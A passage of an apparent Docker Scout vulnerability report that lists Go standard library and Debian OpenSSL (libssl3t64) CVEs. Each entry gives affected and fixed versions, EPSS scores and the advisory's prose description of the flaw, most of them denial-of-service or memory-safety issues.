When using the ReportErrorsWithLegacySemantics(true) option (always set by encoding/json, off by default in encoding/json/v2), a malicious input could cause decoding to construct a large number of error values, leading to CPU and/or memory consumption disproportionate to the input size.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97048?s=golang&n=stdlib&t=golang&vr=%3E%3D1.27.0-0%2C%3C1.27.5"><img alt="high : CVE--2026--97048" src="https://img.shields.io/badge/CVE--2026--97048-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>=1.27.0-0<br/><1.27.5</code></td></tr>
<tr><td>Fixed version</td><td><code>1.27.5</code></td></tr>
<tr><td>EPSS Score</td><td><code>1.142%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>69th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

A maliciously-crafted Content-Type or Content-Disposition header could cause excessive allocations in parsing, by including large numbers of unused RFC 2231 continuation parameters. This affects net/http.Request form parsing, net/http/httputil.ReverseProxy, and mime/multipart.Reader.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97047?s=golang&n=stdlib&t=golang&vr=%3E%3D1.27.0-0%2C%3C1.27.5"><img alt="high : CVE--2026--97047" src="https://img.shields.io/badge/CVE--2026--97047-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>=1.27.0-0<br/><1.27.5</code></td></tr>
<tr><td>Fixed version</td><td><code>1.27.5</code></td></tr>
<tr><td>EPSS Score</td><td><code>1.254%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>71st percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

A malicious backend returning a very large number of trailers could cause excessive consumption in ReverseProxy, due to inefficient trailer deduplication in the net/http server. The server now handles deduplication of large numbers of trailers more efficiently.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97044?s=golang&n=stdlib&t=golang&vr=%3E%3D1.27.0-0%2C%3C1.27.5"><img alt="high : CVE--2026--97044" src="https://img.shields.io/badge/CVE--2026--97044-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>=1.27.0-0<br/><1.27.5</code></td></tr>
<tr><td>Fixed version</td><td><code>1.27.5</code></td></tr>
<tr><td>EPSS Score</td><td><code>1.254%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>71st percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Conversion of Unicode hostnames to ASCII did not limit the maximum size of DNS labels, resulting in potential excessive CPU consumption while processing a long, invalid hostname. IDNA processing now checks the length of labels for validity before conversion.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97054?s=golang&n=stdlib&t=golang&vr=%3E%3D1.27.0-0%2C%3C1.27.4"><img alt="medium : CVE--2026--97054" src="https://img.shields.io/badge/CVE--2026--97054-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>=1.27.0-0<br/><1.27.4</code></td></tr>
<tr><td>Fixed version</td><td><code>1.27.4</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.479%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>43rd percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

For HTTP/1 servers, when MaxBytesReader's limit is exceeded, "Connection: close" header is automatically set without synchronization, which might race with another header being set explicitly in the server handler. As a result, an HTTP/1 server that utilizes MaxBytesReader or MaxBytesHandler can crash due to runtime panic if its handler reads the request body concurrently with writing the response header.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97049?s=golang&n=stdlib&t=golang&vr=%3E%3D1.27.0-0%2C%3C1.27.5"><img alt="medium : CVE--2026--97049" src="https://img.shields.io/badge/CVE--2026--97049-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>=1.27.0-0<br/><1.27.5</code></td></tr>
<tr><td>Fixed version</td><td><code>1.27.5</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.967%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>64th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

A Content-Disposition header containing a small field and/or file name in a long header value (filled with spaces or other parameters) pinned the entire header in memory while only counting the field and file name against parsing limits.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97053?s=golang&n=stdlib&t=golang&vr=%3E%3D1.27.0-0%2C%3C1.27.5"><img alt="low : CVE--2026--97053" src="https://img.shields.io/badge/CVE--2026--97053-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>>=1.27.0-0<br/><1.27.5</code></td></tr>
<tr><td>Fixed version</td><td><code>1.27.5</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.704%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>55th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Under certain circumstances, an HTTPS proxy could observe the content of HTTPS requests sent by a net/http client. If the client is configured to use an https:// proxy, and the client sends an unencrypted HTTP request to some target host via the proxy, the encrypted connection to the proxy was improperly placed in the client connection pool under the address of the target host. A subsequent encrypted HTTPS request to that target would then be sent directly to the proxy.

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 3" src="https://img.shields.io/badge/H-3-e25d68"/> <img alt="medium: 1" src="https://img.shields.io/badge/M-1-fbb552"/> <img alt="low: 10" src="https://img.shields.io/badge/L-10-fce1a9"/> <!-- unspecified: 0 --><strong>libssl3t64</strong> <code>3.5.9-1~deb13u1</code> (deb)</summary>

<small><code>pkg:deb/debian/libssl3t64@3.5.9-1~deb13u1?arch=amd64&distro=debian-13.8&upstream=openssl</code></small><br/>
<a href="https://scout.docker.com/v/CVE-2026-107493?s=debian&n=openssl&ns=debian&t=deb&osn=debian&osv=13&vr=%3C3.5.10-1%7Edeb13u1"><img alt="high : CVE--2026--107493" src="https://img.shields.io/badge/CVE--2026--107493-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.10-1~deb13u1</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.10-1~deb13u1</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.150%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>4th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Issue summary: When an application passes a stack to PEM_X509_INFO_read_bio_ex() to add entries to, and reading fails, OpenSSL frees every entry in the stack, both the old ones and any new ones, but leaves them in the stack.  Impact summary: An application that passes an existing stack to PEM_X509_INFO_read_bio_ex() and keeps using it after a failed read may use memory that was already freed. This can cause a crash or, in principle, memory corruption. Malformed PEM data can make the read fail, but only applications that pass an existing stack are affected, and OpenSSL itself does not do this.  CWE: CWE-416: Use After Free  Description: PEM_X509_INFO_read_bio_ex() reads certificates, CRLs and private keys from PEM data and adds them to a stack of X509_INFO structures. If the application passes a stack that is not NULL, the function adds the new entries to it and must leave the entries that are already there unchanged.  If reading fails, the function frees every entry in the stack. This includes the entries that were there before the call, and the entries added by the call. It does not remove these entries from the stack, so the stack keeps pointers to freed memory. The failure can happen at any point, even before any entry was added. A PEM item with invalid content is enough.  This also happens if the stack was empty: entries added before the failure are freed but stay in the stack.  An application that then reads or frees the stack will use memory that was already freed. This can crash the application or, in principle, corrupt memory.  Only applications that pass a stack that is not NULL are affected. OpenSSL itself never does this. Its own callers, including the code that TLS uses to load CA certificates, always pass NULL. When the stack is NULL, the function frees only the entries that it created itself, which is safe. We expect that very few applications pass an existing stack. An attacker can make the read fail with malformed PEM data, but cannot make an application pass an existing stack.  The same problem affects PEM_X509_INFO_read_bio(), PEM_X509_INFO_read() and PEM_X509_INFO_read_ex(), which use the same code. OpenSSL 1.1.1 and 1.0.2 have only the first two of these functions.  FIPS impact: no The affected code is outside the FIPS module boundary.

---
- openssl 3.6.5-2
https://openssl-library.org/news/secadv/20261117.txt

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-84786?s=debian&n=openssl&ns=debian&t=deb&osn=debian&osv=13&vr=%3C3.5.10-1%7Edeb13u1"><img alt="high : CVE--2026--84786" src="https://img.shields.io/badge/CVE--2026--84786-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.10-1~deb13u1</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.10-1~deb13u1</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.319%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>26th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Issue summary: A DANE-enabled TLS client may crash by dereferencing a NULL pointer when processing an unusual combination of certificate and TLSA records.  Impact summary: The impact is limited to a client crash (potential Denial of Service).  CWE: CWE-476: NULL Pointer Dereference  Description: A DANE-enabled TLS client that supports TLSA records with at least one of the PKIX-TA(0) or PKIX-EE(1) usages alongside the DANE-TA(2) usage may crash by dereferencing a NULL pointer if the server claims a trusted CA's certificate to be its end-entity certificate and has an unusual mix of associated TLSA records.  DANE SMTP clients should not be affected since only the DANE-TA(2) and DANE-EE(3) TLSA record usages are specified applicable in SMTP.  For example, the Postfix MTA is not affected, while the Exim MTA does not at present use OpenSSL's DANE implementation.  Use of DANE in validation of RFC7250 raw public keys (RPKs) is also unaffected, as these only use DANE-EE(3) TLSA records.  Only applications that support combining the DANE PKI with a traditional PKI are potentially affected.  A DANE-enabled browser or similar, that uses OpenSSL's DANE API could be affected.  FIPS impact: no The DANE API is outside the FIPS module boundary.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-107496?s=debian&n=openssl&ns=debian&t=deb&osn=debian&osv=13&vr=%3C3.5.10-1%7Edeb13u1"><img alt="high : CVE--2026--107496" src="https://img.shields.io/badge/CVE--2026--107496-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.10-1~deb13u1</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.10-1~deb13u1</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.399%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>36th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Issue summary: Encrypting a CMS message to an EC certificate whose group order is 1 may cause CMS_encrypt() or CMS_encrypt_ex() to loop indefinitely.  Impact summary: An attacker able to supply the recipient certificate to an application performing CMS encryption can cause that application to loop indefinitely, consuming CPU and resulting in Denial of Service.  CWE: CWE-835: Loop with Unreachable Exit Condition ('Infinite Loop')  Description: CMS_encrypt() and CMS_encrypt_ex() encrypt a message to one or more recipient certificates and, for an EC recipient, generate an ephemeral key in the recipient's group. If the certificate declares a group order of 1, random scalar generation can only produce zero. The key generation routine then retries without limit while waiting for a nonzero private scalar, so the call never returns.  The OpenSSL TLS and QUIC implementations do not use this path. An application is exposed only if it calls CMS_encrypt() or CMS_encrypt_ex() with a recipient certificate whose EC parameters are attacker-controlled. Certificates with normal EC group orders do not trigger the loop.  OpenSSL 4.0 and later reject unknown explicit EC groups in default builds. These versions are affected only when configured with the enable-ec_explicit_curves option.  The result is a hang that consumes a CPU core until the process is interrupted, a Denial of Service. The severity is Low because the attacker must supply the recipient certificate and the application must choose to encrypt to it; ordinary CMS encryption to trusted recipients is unaffected.  The fix makes EC key generation fail when the group has no valid nonzero private scalar, instead of retrying indefinitely.  FIPS impact: no The FIPS modules in 4.1, 4.0, 3.5 and 3.0 are not affected. The FIPS provider does not support arbitrary explicit EC domain parameters, so an order-1 group is rejected during key import before the vulnerable key generation path is reached.

---
- openssl 3.6.5-2
https://openssl-library.org/news/secadv/20261110.txt

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-120666?s=debian&n=openssl&ns=debian&t=deb&osn=debian&osv=13&vr=%3C3.5.10-1%7Edeb13u1"><img alt="medium : CVE--2026--120666" src="https://img.shields.io/badge/CVE--2026--120666-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.10-1~deb13u1</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.10-1~deb13u1</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.396%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>35th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Issue summary: An application that passes additional authenticated data to EVP_EncryptUpdate() or EVP_DecryptUpdate() after the plaintext when using AES-SIV may have that data excluded from authentication, while the call still reports success.  Impact summary: Data an application intended to authenticate within a message is silently left unauthenticated. An attacker can forge the AAD in messages sent or received by such an application.  CWE: CWE-345: Insufficient Verification of Data Authenticity  Description: AES-SIV in the default provider is an AEAD mode, and EVP_EncryptUpdate() and EVP_DecryptUpdate() are expected to fold every piece of additional authenticated data (AAD) into the S2V state before the tag is computed. When an application supplies AAD after the plaintext, aes_siv_cipher() still hands it to ossl_siv128_aad(), but the tag has already been computed and that state is never read again. The call returns success and leaves nothing on the error queue.  Only applications that use AES-SIV through the default provider and pass AAD in that order are exposed. The usual sequence, setting the tag and supplying AAD before the ciphertext, is unaffected, and OpenSSL's own TLS, QUIC and CMS implementations do not use AES-SIV this way. Other AEAD ciphers either reject late AAD or authenticate it.  A signer that supplies AAD after the plaintext produces a tag covering only the AAD sent before it, so an attacker can drop the later AAD and the message still verifies. The severity is Low because the flaw depends on an unusual call order chosen by the application.  FIPS impact: no The AES-SIV algorithms are not FIPS validated.

---
- openssl 3.6.5-2
https://openssl-library.org/news/secadv/20261201.txt

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-95692?s=debian&n=openssl&ns=debian&t=deb&osn=debian&osv=13&vr=%3C3.5.10-1%7Edeb13u1"><img alt="low : CVE--2026--95692" src="https://img.shields.io/badge/CVE--2026--95692-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.10-1~deb13u1</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.10-1~deb13u1</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.449%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>40th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Issue summary: Setting an AES-GCM-SIV IV shorter than the expected nonce length via EVP_CipherInit_ex() may trigger a heap out-of-bounds read. Supplying a longer IV is silently truncated instead of rejected.  Impact summary: An application passing a caller-supplied IV of the wrong length may crash or read beyond its buffer. Because trailing IV bytes are ignored, an attacker who knows one message and tag may forge messages under a different IV.  CWE: CWE-125: Out-of-bounds Read  Description: AES-GCM-SIV copies the caller-supplied IV or nonce into its internal state using a copy whose length is taken from the expected nonce size rather than from the length the caller actually provided. When the caller passes a shorter IV, the copy reads past the end of the caller's buffer; AddressSanitizer confirms a heap out-of-bounds read reached through EVP_CipherInit_ex() into ossl_aes_gcm_siv_init(). When the caller passes a longer IV, the implementation silently discards the trailing bytes instead of rejecting the length.  The truncation breaks the binding between the IV and the computed authentication tag. An attacker who has observed a message and its tag under one IV can produce a message and tag that verify under a different IV whose first bytes match, since the surplus bytes never influence the computation. The message itself is unchanged, so this is a failure of IV commitment rather than a classic existential forgery.  Only applications that call EVP_CipherInit_ex() (or the equivalent provider cipher initialization) with an IV length other than the standard 12 bytes for AES-GCM-SIV are affected. The severity is limited because the out-of-bounds read is small and attacker-controlled only in length, and the forgery requires an unusual IV length choice by the application.  FIPS impact: no The FIPS modules are not affected by this issue, as AES-GCM-SIV is not an approved algorithm.

---
- openssl 3.6.5-2
[bookworm] - openssl <not-affected> (Only affects >= 3.5)
https://openssl-library.org/news/secadv/20261110.txt

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-95691?s=debian&n=openssl&ns=debian&t=deb&osn=debian&osv=13&vr=%3C3.5.10-1%7Edeb13u1"><img alt="low : CVE--2026--95691" src="https://img.shields.io/badge/CVE--2026--95691-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.10-1~deb13u1</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.10-1~deb13u1</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.290%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>22nd percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Issue summary: A retransmitted QUIC CRYPTO frame can release packet storage while the TLS record layer retains a direct pointer into that storage causing use after free.  Impact summary: A malicious QUIC server can cause a heap-use-after-free read in the OpenSSL QUIC client. The server can also identify one allocator-adjacent byte through the client's protected Handshake response.  CWE: CWE-416: Use After Free  Description: During CRYPTO stream processing, a pointer into the first frame's memory on the stream is lent to the TLS handshake processing. The memory must remain stable until it is processed and released. However the processing of retransmitted CRYPTO frames could release the memory if the retransmitted frame fully overlapped the existing frame. This then causes use-after-free read when the TLS handshake processing continues.  The use-after-free read can lead to a Denial-of-Service of the client application or a minor leak of information about the heap memory contents that might be overwritten with other data, subsequently allocated by the application, to the peer.  FIPS impact: no The FIPS module is not affected as the QUIC implementation is outside of the OpenSSL FIPS module boundary.

---
- openssl 3.6.5-2
[bookworm] - openssl <not-affected> (Only affects >= 3.5)
https://openssl-library.org/news/secadv/20261110.txt

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-88823?s=debian&n=openssl&ns=debian&t=deb&osn=debian&osv=13&vr=%3C3.5.10-1%7Edeb13u1"><img alt="low : CVE--2026--88823" src="https://img.shields.io/badge/CVE--2026--88823-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.10-1~deb13u1</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.10-1~deb13u1</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.340%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>29th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Issue summary: The AES-GCM-SIV implementation treats a zero-length Additional Authenticated Data (AAD) update as a reset of all the AAD supplied so far, instead of leaving the AAD unchanged. An application that supplies its AAD in several fragments, one of which is empty, therefore produces or verifies messages whose authentication tag does not cover the AAD supplied before the empty fragment.  Impact summary: Data an application intended to authenticate alongside a message is silently left unauthenticated. An attacker can forge the AAD of such a message.  CWE: CWE-325: Missing Cryptographic Step  Description: An application passing AAD in multiple chunks of which some have zero length will have the previous AAD chunks effectively unauthenticated. Also, on context re-initialisation, the AAD was not reset, which meant that any AAD accumulated from the previous context usage were also included in the AAD of the new message.  The fix makes a zero-length AAD update a no-op and clears any accumulated AAD whenever the context is re-initialised with a key or a nonce. A re-initialisation that only changes parameters keeps the AAD.  FIPS impact: no The FIPS modules are not affected, as AES-GCM-SIV is not a FIPS approved algorithm and is implemented only in the default provider, outside the OpenSSL FIPS module boundary.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-88822?s=debian&n=openssl&ns=debian&t=deb&osn=debian&osv=13&vr=%3C3.5.10-1%7Edeb13u1"><img alt="low : CVE--2026--88822" src="https://img.shields.io/badge/CVE--2026--88822-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.10-1~deb13u1</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.10-1~deb13u1</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.305%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>24th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Issue summary: QUIC, when performing automated peer detection, may allow uninitialized stack data to leak into the received address which is then used as the destination for outgoing packets.  Impact summary: Applications using QUIC's automated peer detection mechanism may receive an invalid address, leading to connection loss and disclosure of uninitialized stack data to an attacker observing the outgoing network traffic.  CWE: CWE-457 (Use of Uninitialized Variable)  Description: The OpenSSL QUIC stack contains a feature in which, when using an already connected socket, it will auto-detect the peer address during the SSL handshake.  This feature uses the getpeername() function, passing a buffer of sufficient length to hold any supported address family, but passes a buffer length that is only sized such that larger addresses, such as IPv6, cannot be retrieved. The getpeername() function however, still returns the full address length, which is accepted as the valid input buffer length, leading to the address buffer containing uninitialized stack data instead of the actual peer address. The invalid peer address is then used as destination for the outgoing packets which leads to a connectivity breakage and a leakage of the uninitialized stack data to passive network observers.  FIPS impact: no The FIPS modules in 4.0, 3.6, 3.5, 3.4, and 3.0 are not affected by this CVE as the affected protocol is not implemented in the FIPS module.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-84785?s=debian&n=openssl&ns=debian&t=deb&osn=debian&osv=13&vr=%3C3.5.10-1%7Edeb13u1"><img alt="low : CVE--2026--84785" src="https://img.shields.io/badge/CVE--2026--84785-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.10-1~deb13u1</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.10-1~deb13u1</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.719%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>56th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Issue summary: A QUIC peer that sends many small out-of-order STREAM fragments while withholding the first byte of the stream may cause OpenSSL to buffer a large number of reassembly nodes occupying much larger memory than the actual data sent.  Impact summary: A remote peer can pin large amounts of memory on a server that accepts incoming QUIC streams, potentially exhausting memory and causing Denial of Service.  CWE: CWE-770: Allocation of Resources Without Limits or Throttling  Description: QUIC receive flow control limits the highest byte offset a peer may reach on a stream. It does not limit how many out-of-order fragments the receiver buffers. OpenSSL allocates a reassembly node for each non-adjacent STREAM fragment and never caps the count. A peer that opens a stream and sends many one-byte fragments at increasing offsets, while withholding the first byte, makes the receiver retain one node per fragment without delivering any data.  Only applications that accept incoming streams are exposed. With the default policy, which rejects peer-initiated streams, the stream is torn down before state accumulates. Because the read side never advances past the missing prefix, the flow control window never slides and the nodes stay pinned for the life of the connection.  The per-stream window bounds the highest offset, so the memory one stream can pin is finite, but it can reach tens of megabytes and, across many streams and connections, drive memory pressure and Denial of Service. The severity is limited because the exhaustion is bounded by flow control and requires a non-default configuration.  FIPS impact: no The affected code is outside the FIPS module boundary.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-35190?s=debian&n=openssl&ns=debian&t=deb&osn=debian&osv=13&vr=%3C3.5.10-1%7Edeb13u1"><img alt="low : CVE--2026--35190" src="https://img.shields.io/badge/CVE--2026--35190-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.10-1~deb13u1</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.10-1~deb13u1</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.254%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>17th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Issue summary: A server configured with the Suite B certificate flag through SSL_CTX_set_cert_flags() and with TLS 1.3 enabled may read past the end of a fixed group list when it processes a ClientHello whose supported_groups and key_share contain no Suite B group.  Impact summary: A remote client can send a ClientHello that makes the server read past the end of a static array. The values read are never returned to the client, so no memory is disclosed; on builds with sanitizers or hardened allocators the read may crash the process, causing Denial of Service.  CWE: CWE-125: Out-of-bounds Read  Description: When the Suite B certificate flag is set, OpenSSL restricts the accepted groups to P-256 and P-384 by substituting a fixed two-element list for the configured group list. The tuple machinery used for key-share selection was not updated for this substitution: tls1_get_group_tuples() still returns the configured tuples, which by default describe eight groups. The server-side walk in tls_parse_ctos_key_share() then advances through the two-element list using those tuple counts without checking the cumulative offset against the number of groups present.  Only applications that call SSL_CTX_set_cert_flags() with SSL_CERT_FLAG_SUITEB_128_LOS and leave TLS 1.3 enabled are affected. The openssl s_server -suiteB_128 option sets an X.509 verification parameter instead, so the stock command line server is not vulnerable. Default configurations do not reach this code.  A client that offers only groups outside the Suite B set, such as X25519, forces every tuple to be walked and the read to run past the array. The bytes read are compared against client group IDs and never sent back, so no memory is disclosed. On builds with address sanitizers or hardened allocators the read can abort the process; in ordinary release builds it reads a few bytes of adjacent constant data.  FIPS impact: no The affected code is outside the FIPS module boundary.

---
- openssl 3.6.5-2
[bookworm] - openssl <not-affected> (Only affects >= 3.5)
https://openssl-library.org/news/secadv/20261117.txt

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-124709?s=debian&n=openssl&ns=debian&t=deb&osn=debian&osv=13&vr=%3C3.5.10-1%7Edeb13u1"><img alt="low : CVE--2026--124709" src="https://img.shields.io/badge/CVE--2026--124709-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.10-1~deb13u1</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.10-1~deb13u1</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.518%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>45th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Issue summary: A QUIC server that rejects a stream opened by the peer may retain that stream's state for the lifetime of the connection if the peer resets the stream before the rejection is signalled, even though the peer's stream credit is returned.  Impact summary: A remote client that completes a QUIC handshake can repeatedly open and reset streams, causing server memory to grow without bound until the process runs out of memory and every connection on it is lost. This is a Denial of Service.  CWE: CWE-401: Missing Release of Memory after Effective Lifetime  Description: QUIC servers track each stream the peer opens. When the incoming stream policy rejects a stream, OpenSSL schedules a STOP_SENDING frame, marks the stream deleted and returns the peer's stream credit. A deleted stream is collected only once its receive part is fully drained, which for a rejected stream means the STOP_SENDING has been acknowledged. If the peer sends RESET_STREAM first, the reset cancels the pending STOP_SENDING, so it is never sent or acknowledged and the stream is never collected.  The default configuration reaches this path. Once a connection has a default stream, meaning the application has read from or written to the connection as the tutorial server does, the effective incoming stream policy rejects streams the application does not accept. Applications that set the REJECT policy explicitly are affected too.  Each retained stream costs about 300 bytes, and the peer's stream credit window paces how quickly they accumulate. A client that keeps the connection open and keeps opening and resetting streams grows server memory without bound. The severity is Low because growth is slow, needs a long-lived connection, and causes no memory corruption or disclosure.  FIPS impact: no The affected code is outside the FIPS module boundary.

---
- openssl 3.6.5-2
[bookworm] - openssl <not-affected> (Only affects >= 3.5)
https://openssl-library.org/news/secadv/20261117.txt

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-121482?s=debian&n=openssl&ns=debian&t=deb&osn=debian&osv=13&vr=%3C3.5.10-1%7Edeb13u1"><img alt="low : CVE--2026--121482" src="https://img.shields.io/badge/CVE--2026--121482-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.10-1~deb13u1</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.10-1~deb13u1</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.319%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>26th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Issue summary: Verifying a maliciously crafted CMS or PKCS#7 SignedData message with CRL checking enabled may consume excessive CPU time, growing with the square of the message size.  Impact summary: An attacker who can submit a CMS or PKCS#7 SignedData message to an application that verifies it with CRL checking enabled can occupy a CPU core for seconds to minutes, causing Denial of Service. Applications that leave CRL checking disabled are not affected.  CWE: CWE-407: Inefficient Algorithmic Complexity  Description: With CRL checking enabled, OpenSSL compares each CRL distribution point of a certificate against the issuing distribution point of every candidate CRL. For a nameRelativeToCRLIssuer distribution point, the full name is the CRL issuer name with the relative name appended. Since the change that deferred this computation, crl_crldp_check() rebuilds that full name for each candidate CRL and frees it again.  CMS_verify() and PKCS7_verify() take both the distribution points and the candidate CRLs from the message, and this scoring runs before any signature is checked. An application is exposed only if it sets X509_V_FLAG_CRL_CHECK on the store and does not pass CMS_NOCRL or PKCS7_NOCRL; CRL checking is off by default. In TLS the CRLs come from the local store, so a peer controls only the distribution point count.  The cost grows with the product of the distribution point count, the CRL count and the issuer name length, all chosen by the message author; a few hundred kilobytes can occupy a CPU core for tens of seconds. Verification still fails as it should, with no crash, no incorrect result and no memory growth. Requiring CRL checking is what limits the severity.  FIPS impact: no The affected code is outside the FIPS module boundary.

---
- openssl 3.6.5-2
[bookworm] - openssl <not-affected> (Vulnerable code not present)
https://openssl-library.org/news/secadv/20261124.txt
https://github.com/openssl/openssl/pull/33546
https://github.com/openssl/openssl/commit/14a9f9ad6e8a17437fb75545f33e4fc56e9d41f6 (openssl-4.1 branch)
https://github.com/openssl/openssl/commit/c37874e29c43e86f5ed94d02275f1c31cf68afb3 (openssl-4.0 branch)

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-107494?s=debian&n=openssl&ns=debian&t=deb&osn=debian&osv=13&vr=%3C3.5.10-1%7Edeb13u1"><img alt="low : CVE--2026--107494" src="https://img.shields.io/badge/CVE--2026--107494-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.10-1~deb13u1</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.10-1~deb13u1</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.499%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>44th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

